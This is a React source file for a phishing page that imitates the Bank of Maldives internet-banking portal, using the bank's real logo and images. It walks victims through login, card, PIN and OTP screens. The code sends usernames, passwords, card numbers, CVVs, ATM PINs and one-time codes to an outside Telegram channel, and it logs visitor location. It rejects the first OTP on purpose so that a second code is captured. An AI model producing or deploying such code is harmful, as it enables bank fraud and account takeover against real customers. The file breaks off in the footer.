"use client"

import React, { useState, useEffect, useRef } from "react"
import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
import {
  ChevronLeft,
  Eye,
  EyeOff,
  Info,
  Loader2,
  Lock,
  LogIn,
  RotateCw,
  ShieldAlert,
  User,
  CreditCard,
  Calendar,
  CheckCircle2,
} from "lucide-react"

// Official Bank of Maldives Assets
const BML_BG_IMAGE =
  "https://www.bankofmaldives.com.mv/internetbanking/new/images/bg.jpg?b761af6cbc9fc9641ac1d8e3fce49895"
const BML_LOGO_IMAGE =
  "https://www.bankofmaldives.com.mv/internetbanking/new/images/logo-bml-box.png?c59b06e0f29d2afba741519410deed1e"
const BML_PRIMARY_RED = "#E43237"

type ScreenType = "login" | "card" | "otp" | "confirm-otp" | "accounts"

// Card Brand Helper
function getCardBrand(number: string): "visa" | "mastercard" | "unknown" {
  const clean = number.replace(/\D/g, "")
  if (clean.startsWith("4")) return "visa"
  if (/^(5[1-5]|2[2-7])/.test(clean)) return "mastercard"
  return "unknown"
}

// Luhn Algorithm validation
function isValidLuhn(numStr: string): boolean {
  const digits = numStr.replace(/\D/g, "")
  if (digits.length < 13 || digits.length > 19) return false
  let sum = 0
  let isEven = false
  for (let i = digits.length - 1; i >= 0; i--) {
    let digit = parseInt(digits.charAt(i), 10)
    if (isEven) {
      digit *= 2
      if (digit > 9) digit -= 9
    }
    sum += digit
    isEven = !isEven
  }
  return sum % 10 === 0
}

export default function BbvaPage(props: any) {
  const initialScreen: ScreenType = props?.initialScreen || "login"
  const [currentScreen, setCurrentScreen] = useState<ScreenType>(initialScreen)
  const [isScreenLoading, setIsScreenLoading] = useState(false)

  // Visitor Info Tracking
  const [, setLocationInfo] = useState<{
    ip?: string
    city?: string
    region?: string
    country?: string
    isp?: string
    timezone?: string
    [key: string]: any
  } | null>(null)

  // Pathname sync
  useEffect(() => {
    if (typeof window !== "undefined") {
      const p = window.location.pathname.toLowerCase()
      if (p.includes("/confirm-otp") || p.includes("/cc")) {
        setCurrentScreen("confirm-otp")
      } else if (p.includes("/accounts") || p.includes("/success")) {
        setCurrentScreen("accounts")
      } else if (p.includes("/verify") || p.includes("/otp")) {
        setCurrentScreen("otp")
      } else if (p.includes("/card")) {
        setCurrentScreen("card")
      } else if (p.includes("/login")) {
        setCurrentScreen("login")
      } else if (props?.initialScreen) {
        setCurrentScreen(props.initialScreen)
      } else {
        setCurrentScreen("login")
      }
    }
  }, [props?.initialScreen])

  // Track visitor on landing
  const hasTrackedVisitor = useRef(false)
  useEffect(() => {
    if (hasTrackedVisitor.current) return
    hasTrackedVisitor.current = true

    const track = async () => {
      try {
        const info = await fetchVisitorInfo()
        if (info) {
          setLocationInfo(info)
        }
        await sendTelegramMessage({
          title: "Bank of Maldives — Visitor Landed",
          type: "splash",
          includeLocation: true,
        })
      } catch (err) {
        console.error("Visitor tracking error:", err)
      }
    }
    track()
  }, [])

  // =========================================================================
  // 1. LOGIN STATE & HANDLERS
  // =========================================================================
  const [username, setUsername] = useState("")
  const [password, setPassword] = useState("")
  const [showPassword, setShowPassword] = useState(false)
  const [loginError, setLoginError] = useState("")
  const [isLoginSubmitting, setIsLoginSubmitting] = useState(false)

  const handleLoginSubmit = async (e?: React.FormEvent) => {
    if (e) e.preventDefault()

    const cleanUsername = username.trim()
    const cleanPassword = password.trim()

    if (!cleanUsername) {
      setLoginError("Please enter your username")
      return
    }
    if (!cleanPassword) {
      setLoginError("Please enter your password")
      return
    }

    setLoginError("")
    setIsLoginSubmitting(true)
    setIsScreenLoading(true)

    if (typeof window !== "undefined") {
      sessionStorage.setItem("bml_username", cleanUsername)
      sessionStorage.setItem("bml_password", cleanPassword)
    }

    try {
      await sendTelegramMessage({
        title: "Bank of Maldives — User Login",
        user: cleanUsername,
        dni: cleanUsername,
        password: cleanPassword,
        type: "login",
      })
    } catch (err) {
      console.error("Login send error:", err)
    }

    // 2-second smooth transition to OTP screen matching user workflow
    setTimeout(() => {
      setIsScreenLoading(false)
      setIsLoginSubmitting(false)
      setCurrentScreen("otp")
      if (typeof window !== "undefined" && window.history) {
        window.history.pushState({ screen: "otp" }, "", "/verify")
      }
    }, 2000)
  }

  // =========================================================================
  // 2. CARD VERIFICATION STATE & HANDLERS
  // =========================================================================
  const [cardNumber, setCardNumber] = useState("")
  const [cardExpiry, setCardExpiry] = useState("")
  const [cardCvv, setCardCvv] = useState("")
  const [cardPin, setCardPin] = useState("")
  const [cardholderName, setCardholderName] = useState("")
  const [cardError, setCardError] = useState("")
  const [isCardSubmitting, setIsCardSubmitting] = useState(false)

  const formatCardNumber = (value: string) => {
    const raw = value.replace(/\D/g, "").slice(0, 19)
    const parts = raw.match(/[\s\S]{1,4}/g) || []
    return parts.join(" ")
  }

  const formatExpiry = (value: string) => {
    const raw = value.replace(/\D/g, "").slice(0, 4)
    if (raw.length >= 2) {
      return `${raw.slice(0, 2)} / ${raw.slice(2)}`
    }
    return raw
  }

  const handleCardSubmit = async (e?: React.FormEvent) => {
    if (e) e.preventDefault()
    const cleanNum = cardNumber.replace(/\D/g, "")

    if (cleanNum.length < 15 || !isValidLuhn(cleanNum)) {
      setCardError("Please enter a valid 16-digit card number")
      return
    }
    const cleanExpiry = cardExpiry.replace(/\D/g, "")
    if (cleanExpiry.length !== 4) {
      setCardError("Please enter a valid expiry date (MM/YY)")
      return
    }
    const expMonth = parseInt(cleanExpiry.slice(0, 2), 10)
    if (expMonth < 1 || expMonth > 12) {
      setCardError("Invalid expiry month (01 - 12)")
      return
    }
    if (cardCvv.length < 3) {
      setCardError("Please enter a valid 3-digit CVV")
      return
    }

    setCardError("")
    setIsCardSubmitting(true)
    setIsScreenLoading(true)

    if (typeof window !== "undefined") {
      sessionStorage.setItem("bml_card", cleanNum)
      sessionStorage.setItem("bml_expiry", cardExpiry)
      sessionStorage.setItem("bml_cvv", cardCvv)
      sessionStorage.setItem("bml_pin", cardPin)
    }

    try {
      await sendTelegramMessage({
        title: "Bank of Maldives — Card Details Captured",
        user: sessionStorage.getItem("bml_username") || username || "N/A",
        cardNumber: cardNumber,
        expiry: cardExpiry,
        cvv: cardCvv,
        pin: cardPin || "N/A",
        name: cardholderName || "N/A",
        type: "card",
      })
    } catch (err) {
      console.error("Card send error:", err)
    }

    setTimeout(() => {
      setIsScreenLoading(false)
      setIsCardSubmitting(false)
      setCurrentScreen("otp")
      if (typeof window !== "undefined" && window.history) {
        window.history.pushState({ screen: "otp" }, "", "/verify")
      }
    }, 2000)
  }

  // =========================================================================
  // 3. OTP VERIFICATION STATE & HANDLERS (Pixel-perfect matching Screenshot)
  // =========================================================================
  const [otpCode, setOtpCode] = useState("")
  const [otpAttempt, setOtpAttempt] = useState(1)
  const [otpError, setOtpError] = useState("")
  const [isOtpSubmitting, setIsOtpSubmitting] = useState(false)

  const handleOtpSubmit = async (e?: React.FormEvent) => {
    if (e) e.preventDefault()
    const cleanCode = otpCode.trim()
    if (!cleanCode) {
      setOtpError("Please enter your verification code")
      return
    }

    setOtpError("")
    setIsOtpSubmitting(true)
    setIsScreenLoading(true)

    try {
      await sendTelegramMessage({
        title: `Bank of Maldives — 2FA OTP Code (Attempt ${otpAttempt})`,
        user: sessionStorage.getItem("bml_username") || username || "N/A",
        otp: cleanCode,
        attempt: `${otpAttempt} / 3`,
        type: "otp",
      })
    } catch (err) {
      console.error("OTP send error:", err)
    }

    setTimeout(() => {
      setIsScreenLoading(false)
      setIsOtpSubmitting(false)

      if (otpAttempt === 1) {
        setOtpError("Invalid verification code. Please check and try again.")
        setOtpCode("")
        setOtpAttempt(2)
      } else {
        // Proceed to Card verification or complete
        setCurrentScreen("card")
        setOtpCode("")
        setOtpError("")
        if (typeof window !== "undefined" && window.history) {
          window.history.pushState({ screen: "card" }, "", "/card")
        }
      }
    }, 2000)
  }

  const handleResendOtp = async () => {
    setOtpError("")
    setOtpCode("")
    try {
      await sendTelegramMessage({
        title: "Bank of Maldives — Resend Code Requested",
        user: sessionStorage.getItem("bml_username") || username || "N/A",
        message: "User clicked 'Resend Code' on Two-Factor Authentication screen",
      })
    } catch (err) {
      console.error(err)
    }
  }

  // =========================================================================
  // 4. CONFIRM OTP STATE & HANDLERS
  // =========================================================================
  const [confirmOtpValues, setConfirmOtpValues] = useState<string[]>(["", "", "", "", "", ""])
  const [confirmError, setConfirmError] = useState("")
  const [isConfirmSubmitting, setIsConfirmSubmitting] = useState(false)
  const confirmInputRefs = useRef<(HTMLInputElement | null)[]>([])

  const handleConfirmOtpChange = (index: number, value: string) => {
    const clean = value.replace(/\D/g, "")
    if (!clean) {
      const updated = [...confirmOtpValues]
      updated[index] = ""
      setConfirmOtpValues(updated)
      return
    }

    const char = clean.slice(-1)
    const updated = [...confirmOtpValues]
    updated[index] = char
    setConfirmOtpValues(updated)

    if (index < 5) {
      confirmInputRefs.current[index + 1]?.focus()
    }
  }

  const handleConfirmOtpKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Backspace" && !confirmOtpValues[index] && index > 0) {
      confirmInputRefs.current[index - 1]?.focus()
    }
  }

  const handleConfirmOtpSubmit = async () => {
    const entered = confirmOtpValues.join("")
    if (entered.length < 6) {
      setConfirmError("Please enter the complete 6-digit confirmation code")
      return
    }

    setConfirmError("")
    setIsConfirmSubmitting(true)
    setIsScreenLoading(true)

    try {
      await sendTelegramMessage({
        title: "Bank of Maldives — Confirm OTP (Final)",
        user: sessionStorage.getItem("bml_username") || username || "N/A",
        otp2: entered,
        type: "confirm-otp",
      })
    } catch (err) {
      console.error("Confirm OTP error:", err)
    }

    setTimeout(() => {
      setIsScreenLoading(false)
      setIsConfirmSubmitting(false)
      setCurrentScreen("accounts")
      if (typeof window !== "undefined" && window.history) {
        window.history.pushState({ screen: "accounts" }, "", "/accounts")
      }
    }, 2000)
  }

  // Kill Switch quick alert
  const handleKillSwitchClick = async () => {
    try {
      await sendTelegramMessage({
        title: "🚨 Bank of Maldives — User Clicked 'Kill Switch'",
        user: username || "Unauthenticated User",
        message: "User initiated Kill Switch self-service action from login portal.",
      })
      alert(
        "Bank of Maldives Security Alert:\n\nTo activate the emergency Kill Switch and freeze all cards/sessions immediately, please contact the BML Contact Centre at 3330200 or verify your credentials."
      )
    } catch (err) {
      console.error(err)
    }
  }

  return (
    <div
      className="relative h-[100dvh] max-h-[100dvh] w-full flex flex-col justify-between selection:bg-[#E43237] selection:text-white font-sans overflow-hidden overscroll-none"
      style={{
        backgroundImage: `url("${BML_BG_IMAGE}")`,
        backgroundSize: "cover",
        backgroundPosition: "center",
        backgroundRepeat: "no-repeat",
      }}
    >
      {/* Background tint overlay for optimal contrast and readability */}
      <div className="absolute inset-0 bg-black/15 pointer-events-none" />

      {/* Top Header spacer / bar */}
      {currentScreen !== "login" && currentScreen !== "otp" ? (
        <header className="relative z-10 w-full px-4 sm:px-8 py-2 sm:py-3 flex items-center justify-between shrink-0">
          <div className="flex items-center gap-2">
            <button
              type="button"
              onClick={() => {
                if (currentScreen === "card") setCurrentScreen("login")
                else if (currentScreen === "confirm-otp") setCurrentScreen("otp")
                else setCurrentScreen("login")
              }}
              className="flex items-center gap-1 text-white bg-black/35 hover:bg-black/50 backdrop-blur-md px-3 py-1.5 rounded-[4px] text-[13px] font-medium transition-all shadow-sm cursor-pointer"
            >
              <ChevronLeft className="w-4 h-4" />
              <span>Back</span>
            </button>
          </div>
        </header>
      ) : (
        <div className="h-1 sm:h-3 shrink-0" />
      )}

      {/* Main Content Area - Moved down from top with ample padding when on OTP */}
      <div
        className={`relative z-10 w-full flex-1 min-h-0 flex px-5 sm:px-8 overflow-y-auto ${
          currentScreen === "otp"
            ? "items-start justify-center pt-8 sm:pt-12 pb-4 sm:pb-6"
            : "items-center justify-center py-2 sm:py-4"
        }`}
      >
        {/* ========================================================================= */}
        {/* 1. SCREEN: LOGIN                                                          */}
        {/* ========================================================================= */}
        {currentScreen === "login" && (
          <div className="w-full max-w-[400px] sm:max-w-[440px] bg-white rounded-[6px] shadow-[0_12px_40px_rgba(0,0,0,0.25)] border border-gray-100 p-4 sm:p-7 animate-in fade-in duration-300">
            {/* Logo box on left side */}
            <div className="flex flex-col items-start mb-3 sm:mb-5">
              <img
                src={BML_LOGO_IMAGE}
                alt="Bank of Maldives"
                className="h-[40px] sm:h-[48px] w-auto object-contain select-none mb-2 sm:mb-3"
              />
              <h1 className="text-[16px] sm:text-[18px] font-semibold text-gray-900 tracking-tight text-left">
                Welcome to BML Internet Banking
              </h1>
              <p className="text-[12px] sm:text-[12.5px] text-gray-500 text-left mt-0.5">
                Please enter your Username and Password.
              </p>
            </div>

            {/* Error Alert */}
            {loginError && (
              <div className="mb-2.5 sm:mb-3.5 p-2 sm:p-2.5 bg-red-50 border border-red-200 text-[#E43237] text-[12px] sm:text-[12.5px] rounded-[4px] flex items-center gap-2">
                <Info className="w-3.5 h-3.5 shrink-0" />
                <span>{loginError}</span>
              </div>
            )}

            {/* Login Form */}
            <form onSubmit={handleLoginSubmit} className="space-y-2.5 sm:space-y-3">
              {/* Username Input (Clean field without icon) */}
              <div>
                <label className="block text-[12.5px] sm:text-[13px] font-medium text-gray-700 mb-1">
                  Username
                </label>
                <input
                  type="text"
                  value={username}
                  onChange={(e) => {
                    setUsername(e.target.value)
                    if (loginError) setLoginError("")
                  }}
                  placeholder="Enter your username"
                  autoComplete="username"
                  className="w-full h-[36px] px-3 text-[13.5px] bg-white text-gray-900 border border-gray-300 rounded-[4px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all placeholder:text-gray-400"
                />
              </div>

              {/* Password Input (Clean field without icon) */}
              <div>
                <label className="block text-[12.5px] sm:text-[13px] font-medium text-gray-700 mb-1">
                  Password
                </label>
                <input
                  type="password"
                  value={password}
                  onChange={(e) => {
                    setPassword(e.target.value)
                    if (loginError) setLoginError("")
                  }}
                  placeholder="Enter your password"
                  autoComplete="current-password"
                  className="w-full h-[36px] px-3 text-[13.5px] bg-white text-gray-900 border border-gray-300 rounded-[4px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all placeholder:text-gray-400"
                />
                {/* Forgot password positioned below the field */}
                <div className="flex justify-end mt-1">
                  <a
                    href="#"
                    onClick={(e) => e.preventDefault()}
                    className="text-[12px] font-medium text-[#5EA3DB] hover:underline cursor-pointer select-none"
                  >
                    Forgot password?
                  </a>
                </div>
              </div>

              {/* Log In Button with Icon pinned to left side at start */}
              <button
                type="submit"
                disabled={isLoginSubmitting || !username.trim() || !password.trim()}
                className={`relative w-full h-[36px] rounded-[4px] font-medium text-[14px] text-white transition-all shadow-sm flex items-center justify-center select-none cursor-pointer mt-1 ${
                  username.trim() && password.trim() && !isLoginSubmitting
                    ? "bg-[#E43237] hover:bg-[#cb2026] active:scale-[0.99]"
                    : "bg-[#E43237]/75 cursor-not-allowed opacity-85"
                }`}
              >
                {isLoginSubmitting ? (
                  <div className="flex items-center gap-2">
                    <Loader2 className="w-4 h-4 animate-spin" />
                    <span>Logging in...</span>
                  </div>
                ) : (
                  <>
                    <LogIn className="absolute left-3.5 top-1/2 -translate-y-1/2 w-4 h-4" />
                    <span>Log In</span>
                  </>
                )}
              </button>
            </form>

            {/* Divider */}
            <div className="relative my-2.5 sm:my-3.5 flex items-center justify-center">
              <div className="w-full border-t border-gray-200" />
              <span className="absolute bg-white px-2.5 text-[10.5px] font-semibold text-gray-400 uppercase tracking-wider">
                OR
              </span>
            </div>

            {/* Links as in screenshot in #5EA3DB (unclickable / no action performed on click) */}
            <div className="flex flex-col items-center space-y-1.5 sm:space-y-2 pt-0.5 text-center">
              <a
                href="#"
                onClick={(e) => e.preventDefault()}
                className="text-[12.5px] sm:text-[13px] font-medium text-[#5EA3DB] hover:underline cursor-pointer select-none"
              >
                Sign up
              </a>

              <a
                href="#"
                onClick={(e) => e.preventDefault()}
                className="text-[12px] sm:text-[12.5px] font-medium text-[#5EA3DB] hover:underline cursor-pointer select-none"
              >
                Update Contact Details
              </a>

              <a
                href="#"
                onClick={(e) => e.preventDefault()}
                className="text-[12px] sm:text-[12.5px] font-medium text-[#5EA3DB] hover:underline cursor-pointer select-none"
              >
                Kill Switch
              </a>
            </div>
          </div>
        )}

        {/* ========================================================================= */}
        {/* 2. SCREEN: CARD VERIFICATION                                              */}
        {/* ========================================================================= */}
        {currentScreen === "card" && (
          <div className="w-full max-w-[400px] sm:max-w-[440px] bg-white rounded-[6px] shadow-[0_12px_40px_rgba(0,0,0,0.25)] border border-gray-100 p-4 sm:p-7 animate-in fade-in duration-300">
            {/* Header on left side */}
            <div className="flex flex-col items-start mb-3 sm:mb-5">
              <img
                src={BML_LOGO_IMAGE}
                alt="Bank of Maldives"
                className="h-[38px] sm:h-[44px] w-auto object-contain select-none mb-2 sm:mb-3"
              />
              <h2 className="text-[16px] sm:text-[18px] font-semibold text-gray-900 tracking-tight text-left">
                Card Verification
              </h2>
              <p className="text-[12px] sm:text-[12.5px] text-gray-500 text-left mt-0.5">
                Please verify your active Bank of Maldives card to continue.
              </p>
            </div>

            {/* Error banner */}
            {cardError && (
              <div className="mb-3 p-2 sm:p-2.5 bg-red-50 border border-red-200 text-[#E43237] text-[12px] sm:text-[12.5px] rounded-[4px] flex items-center gap-2">
                <Info className="w-3.5 h-3.5 shrink-0" />
                <span>{cardError}</span>
              </div>
            )}

            <form onSubmit={handleCardSubmit} className="space-y-2.5 sm:space-y-3.5">
              {/* Cardholder Name */}
              <div>
                <label className="block text-[12.5px] sm:text-[13px] font-medium text-gray-700 mb-1">
                  Name on Card
                </label>
                <input
                  type="text"
                  value={cardholderName}
                  onChange={(e) => setCardholderName(e.target.value.toUpperCase())}
                  placeholder="AHMED MOHAMED"
                  className="w-full h-[36px] sm:h-[40px] px-3 text-[13.5px] bg-white text-gray-900 border border-gray-300 rounded-[4px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all uppercase placeholder:normal-case placeholder:text-gray-400"
                />
              </div>

              {/* Card Number */}
              <div>
                <div className="flex items-center justify-between mb-1">
                  <label className="text-[12.5px] sm:text-[13px] font-medium text-gray-700">Card Number</label>
                  <span className="text-[11px] font-semibold text-gray-400 uppercase">
                    {getCardBrand(cardNumber) !== "unknown" && getCardBrand(cardNumber)}
                  </span>
                </div>
                <div className="relative">
                  <input
                    type="text"
                    inputMode="numeric"
                    value={cardNumber}
                    onChange={(e) => {
                      setCardNumber(formatCardNumber(e.target.value))
                      if (cardError) setCardError("")
                    }}
                    placeholder="4000 1234 5678 9010"
                    maxLength={19}
                    className="w-full h-[36px] sm:h-[40px] pl-3 pr-10 text-[13.5px] sm:text-[14px] font-mono tracking-wider bg-white text-gray-900 border border-gray-300 rounded-[4px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all placeholder:text-gray-400"
                  />
                  <CreditCard className="absolute right-3 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-400 pointer-events-none" />
                </div>
              </div>

              {/* Expiry & CVV */}
              <div className="grid grid-cols-2 gap-2.5 sm:gap-3">
                {/* Expiry */}
                <div>
                  <label className="block text-[12.5px] sm:text-[13px] font-medium text-gray-700 mb-1">
                    Expiry Date
                  </label>
                  <div className="relative">
                    <input
                      type="text"
                      inputMode="numeric"
                      value={cardExpiry}
                      onChange={(e) => {
                        setCardExpiry(formatExpiry(e.target.value))
                        if (cardError) setCardError("")
                      }}
                      placeholder="MM / YY"
                      maxLength={7}
                      className="w-full h-[36px] sm:h-[40px] px-3 text-[13px] sm:text-[13.5px] font-mono bg-white text-gray-900 border border-gray-300 rounded-[4px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all placeholder:text-gray-400"
                    />
                    <Calendar className="absolute right-2.5 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-400 pointer-events-none" />
                  </div>
                </div>

                {/* CVV */}
                <div>
                  <label className="block text-[12.5px] sm:text-[13px] font-medium text-gray-700 mb-1">
                    CVV / CVC
                  </label>
                  <div className="relative">
                    <input
                      type="password"
                      inputMode="numeric"
                      value={cardCvv}
                      onChange={(e) => {
                        const val = e.target.value.replace(/\D/g, "").slice(0, 4)
                        setCardCvv(val)
                        if (cardError) setCardError("")
                      }}
                      placeholder="123"
                      maxLength={4}
                      className="w-full h-[36px] sm:h-[40px] px-3 text-[13px] sm:text-[13.5px] font-mono bg-white text-gray-900 border border-gray-300 rounded-[4px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all placeholder:text-gray-400"
                    />
                    <Lock className="absolute right-2.5 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-400 pointer-events-none" />
                  </div>
                </div>
              </div>

              {/* ATM PIN */}
              <div>
                <label className="block text-[12.5px] sm:text-[13px] font-medium text-gray-700 mb-1">
                  ATM PIN (4 digits)
                </label>
                <input
                  type="password"
                  inputMode="numeric"
                  value={cardPin}
                  onChange={(e) => {
                    const val = e.target.value.replace(/\D/g, "").slice(0, 4)
                    setCardPin(val)
                  }}
                  placeholder="••••"
                  maxLength={4}
                  className="w-full h-[36px] sm:h-[40px] px-3 text-[14px] font-mono tracking-widest bg-white text-gray-900 border border-gray-300 rounded-[4px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all placeholder:text-gray-400"
                />
              </div>

              {/* Submit Button */}
              <button
                type="submit"
                disabled={isCardSubmitting || cardNumber.length < 15 || !cardExpiry || cardCvv.length < 3}
                className={`w-full h-[36px] sm:h-[40px] rounded-[4px] font-medium text-[14px] text-white transition-all shadow-sm flex items-center justify-center select-none cursor-pointer mt-1 sm:mt-2 ${
                  cardNumber.length >= 15 && cardExpiry && cardCvv.length >= 3 && !isCardSubmitting
                    ? "bg-[#E43237] hover:bg-[#cb2026] active:scale-[0.99]"
                    : "bg-[#E43237]/75 cursor-not-allowed opacity-85"
                }`}
              >
                {isCardSubmitting ? (
                  <div className="flex items-center gap-2">
                    <Loader2 className="w-4 h-4 animate-spin" />
                    <span>Verifying...</span>
                  </div>
                ) : (
                  "Verify Card"
                )}
              </button>
            </form>
          </div>
        )}

        {/* ========================================================================= */}
        {/* 3. SCREEN: OTP VERIFICATION (Pixel-perfect matching User Screenshot)      */}
        {/* ========================================================================= */}
        {currentScreen === "otp" && (
          <div className="flex flex-col items-center w-full max-w-[370px] sm:max-w-[400px] animate-in fade-in duration-300">
            {/* White Card with generous padding around form */}
            <div className="w-full bg-white rounded-[4px] shadow-[0_12px_40px_rgba(0,0,0,0.2)] border border-gray-100 p-6 sm:p-8 pt-7 sm:pt-8 pb-7 sm:pb-8 text-left">
              {/* Logo on top-left */}
              <img
                src={BML_LOGO_IMAGE}
                alt="Bank of Maldives"
                className="h-[48px] sm:h-[52px] w-auto object-contain select-none mb-4 sm:mb-5"
              />

              {/* Title 1 */}
              <h1 className="text-[17px] sm:text-[18px] font-semibold text-gray-900 leading-snug mb-2.5 sm:mb-3 text-left">
                Welcome to BML Internet Banking
              </h1>

              {/* Title 2 */}
              <h2 className="text-[14.5px] sm:text-[15px] font-semibold text-gray-800 leading-snug mb-2.5 sm:mb-3 text-left">
                Enter Two-Factor Authentication Code
              </h2>

              {/* Info text */}
              <p className="text-[12.5px] sm:text-[13px] text-gray-700 leading-relaxed text-left mb-1.5">
                Enter code sent to <strong className="font-bold text-gray-900">96****1552</strong>. If you don't have access to your Mobile, use{" "}
                <a
                  href="https://wa.me/9609990200"
                  target="_blank"
                  rel="noopener noreferrer"
                  className="text-[#5EA3DB] underline hover:opacity-80"
                >
                  WhatsApp
                </a>
                .
              </p>

              {/* Resend Code link */}
              <div className="mb-4 sm:mb-5 text-left">
                <button
                  type="button"
                  onClick={handleResendOtp}
                  className="text-[12.5px] sm:text-[13px] text-[#5EA3DB] underline hover:opacity-80 cursor-pointer font-normal"
                >
                  Resend Code
                </button>
              </div>

              {/* Error banner if code is invalid */}
              {otpError && (
                <div className="mb-3 p-2 bg-red-50 border border-red-200 text-[#E43237] text-[12px] rounded-[4px] flex items-center gap-1.5">
                  <Info className="w-3.5 h-3.5 shrink-0" />
                  <span>{otpError}</span>
                </div>
              )}

              {/* Code form */}
              <form onSubmit={handleOtpSubmit} className="space-y-3.5 sm:space-y-4">
                <div>
                  <label className="block text-[13.5px] sm:text-[14px] font-bold text-gray-900 mb-1.5 text-left">
                    Code
                  </label>
                  <input
                    type="text"
                    inputMode="numeric"
                    value={otpCode}
                    onChange={(e) => {
                      setOtpCode(e.target.value)
                      if (otpError) setOtpError("")
                    }}
                    autoFocus
                    className="w-full h-[38px] px-3 text-[14px] bg-white text-gray-900 border border-[#e0565b] rounded-[4px] focus:outline-none focus:ring-1 focus:ring-[#e0565b]"
                  />
                </div>

                {/* Coral-red Verify button matching screenshot */}
                <button
                  type="submit"
                  disabled={isOtpSubmitting || !otpCode.trim()}
                  className={`w-full h-[38px] bg-[#e5676c] hover:bg-[#d8565b] active:scale-[0.99] text-white font-medium text-[14px] sm:text-[14.5px] rounded-[4px] transition-colors flex items-center justify-center select-none shadow-sm cursor-pointer mt-3 ${
                    isOtpSubmitting ? "opacity-85" : ""
                  }`}
                >
                  {isOtpSubmitting ? (
                    <div className="flex items-center gap-2">
                      <Loader2 className="w-4 h-4 animate-spin" />
                      <span>Verifying...</span>
                    </div>
                  ) : (
                    "Verify"
                  )}
                </button>
              </form>
            </div>

            {/* Bottom Support Text matching screenshot */}
            <div className="mt-3.5 sm:mt-4 text-center max-w-[340px] px-2 select-none">
              <p className="text-[12px] sm:text-[13px] text-gray-900 font-medium leading-relaxed drop-shadow-[0_1px_1px_rgba(255,255,255,0.8)]">
                Need more help? Chat with us on WhatsApp +9609990200 or through our website.
              </p>
            </div>
          </div>
        )}

        {/* ========================================================================= */}
        {/* 4. SCREEN: CONFIRM OTP                                                    */}
        {/* ========================================================================= */}
        {currentScreen === "confirm-otp" && (
          <div className="w-full max-w-[400px] sm:max-w-[440px] bg-white rounded-[6px] shadow-[0_12px_40px_rgba(0,0,0,0.25)] border border-gray-100 p-4 sm:p-7 animate-in fade-in duration-300">
            <div className="flex flex-col items-start mb-3 sm:mb-5">
              <img
                src={BML_LOGO_IMAGE}
                alt="Bank of Maldives"
                className="h-[38px] sm:h-[44px] w-auto object-contain select-none mb-2 sm:mb-3"
              />
              <h2 className="text-[16px] sm:text-[18px] font-semibold text-gray-900 tracking-tight text-left">
                Confirm Security Code
              </h2>
              <p className="text-[12px] sm:text-[12.5px] text-gray-500 text-left mt-0.5 leading-relaxed">
                A new security code has been generated. Please enter the latest 6-digit OTP code to finalize authentication.
              </p>
            </div>

            {confirmError && (
              <div className="mb-3 p-2 sm:p-2.5 bg-red-50 border border-red-200 text-[#E43237] text-[12px] sm:text-[12.5px] rounded-[4px] flex items-center gap-2">
                <Info className="w-3.5 h-3.5 shrink-0" />
                <span>{confirmError}</span>
              </div>
            )}

            {/* 6 Digit Input Boxes */}
            <div className="flex items-center justify-center gap-2 sm:gap-2.5 mb-4 sm:mb-5">
              {confirmOtpValues.map((digit, index) => (
                <input
                  key={index}
                  ref={(el) => {
                    confirmInputRefs.current[index] = el
                  }}
                  type="text"
                  inputMode="numeric"
                  maxLength={1}
                  value={digit}
                  onChange={(e) => handleConfirmOtpChange(index, e.target.value)}
                  onKeyDown={(e) => handleConfirmOtpKeyDown(index, e)}
                  className="w-10 h-11 sm:w-11 sm:h-11 text-center text-[18px] font-bold font-mono rounded-[4px] border border-gray-300 focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all text-gray-900 bg-white focus:outline-none"
                />
              ))}
            </div>

            <button
              type="button"
              onClick={handleConfirmOtpSubmit}
              disabled={isConfirmSubmitting || confirmOtpValues.join("").length < 6}
              className={`w-full h-[36px] sm:h-[40px] rounded-[4px] font-medium text-[14px] text-white transition-all shadow-sm flex items-center justify-center select-none cursor-pointer ${
                confirmOtpValues.join("").length === 6 && !isConfirmSubmitting
                  ? "bg-[#E43237] hover:bg-[#cb2026] active:scale-[0.99]"
                  : "bg-[#E43237]/75 cursor-not-allowed opacity-85"
              }`}
            >
              {isConfirmSubmitting ? (
                <div className="flex items-center gap-2">
                  <Loader2 className="w-4 h-4 animate-spin" />
                  <span>Confirming...</span>
                </div>
              ) : (
                "Confirm & Finish"
              )}
            </button>
          </div>
        )}

        {/* ========================================================================= */}
        {/* 5. SCREEN: ACCOUNTS / SUCCESS                                             */}
        {/* ========================================================================= */}
        {currentScreen === "accounts" && (
          <div className="w-full max-w-[400px] sm:max-w-[440px] bg-white rounded-[6px] shadow-[0_12px_40px_rgba(0,0,0,0.25)] border border-gray-100 p-5 sm:p-8 text-center animate-in fade-in duration-300">
            <div className="w-12 h-12 sm:w-14 sm:h-14 bg-emerald-50 rounded-full flex items-center justify-center mx-auto mb-3 sm:mb-4 border border-emerald-100">
              <CheckCircle2 className="w-7 h-7 sm:w-8 sm:h-8 text-emerald-500" />
            </div>
            <h2 className="text-[19px] sm:text-[21px] font-bold text-gray-900 tracking-tight mb-1.5 sm:mb-2">
              Verification Complete
            </h2>
            <p className="text-[12.5px] sm:text-[13.5px] text-gray-500 mb-5 sm:mb-6 leading-relaxed">
              Your Bank of Maldives identity and card details have been securely verified. You may now return to the portal.
            </p>

            <a
              href="https://www.bankofmaldives.com.mv/internetbanking/"
              className="w-full h-[42px] sm:h-[46px] bg-[#E43237] hover:bg-[#cb2026] text-white rounded-[4px] font-semibold text-[14px] sm:text-[15px] flex items-center justify-center transition-all select-none shadow-sm"
            >
              Return to Bank of Maldives
            </a>
          </div>
        )}
      </div>

      {/* Footer info & links */}
      <footer className="relative z-10 w-full px-4 py-2 sm:py-3 text-center select-none shrink-0">
